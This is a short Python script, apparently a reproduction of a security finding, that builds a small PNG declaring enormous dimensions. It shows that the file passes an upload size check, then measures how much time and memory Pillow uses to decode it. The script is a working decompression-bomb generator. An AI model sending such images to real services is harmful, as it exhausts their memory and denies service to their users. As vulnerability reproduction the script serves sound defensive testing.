# S18 reproduction: a tiny PNG with huge dimensions, decoded the way deploy/scan-service/server.py does it.
import io, struct, sys, time, zlib, resource, warnings

def png(w, h):
    def chunk(tag, data):
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)
    row = b"\x00" + b"\x00" * ((w + 7) // 8)          # filter byte + 1-bit grayscale pixels
    co = zlib.compressobj(9)
    out = bytearray()
    for _ in range(h):
        out += co.compress(row)
    out += co.flush()
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 1, 0, 0, 0, 0)) + chunk(b"IDAT", bytes(out)) + chunk(b"IEND", b"")

side = int(sys.argv[1]) if len(sys.argv) > 1 else 10000
raw = png(side, side)
print("png bytes:", len(raw), "pixels: %.1f Mpx" % (side * side / 1e6))
# Node's photoOf: 1000 <= bytes <= 1_600_000 and the PNG magic
print("passes photoOf size check:", 1000 <= len(raw) <= 1_600_000, "magic:", raw[:4].hex() == "89504e47")

from PIL import Image, ImageOps
import PIL
print("Pillow", PIL.__version__, "MAX_IMAGE_PIXELS", Image.MAX_IMAGE_PIXELS)
rss0 = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
t0 = time.perf_counter()
with warnings.catch_warnings(record=True) as w:
    warnings.simplefilter("always")
    try:
        img = ImageOps.exif_transpose(Image.open(io.BytesIO(raw))).convert("RGB")
        print("decoded:", img.size, img.mode, "in %.2f s" % (time.perf_counter() - t0))
    except Exception as e:
        print("raised:", type(e).__name__, e)
    print("warnings:", [str(x.category.__name__) for x in w])
rss1 = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
div = 1024 * 1024 if sys.platform == "darwin" else 1024
print("peak RSS before: %.0f MB, after: %.0f MB" % (rss0 / div, rss1 / div))
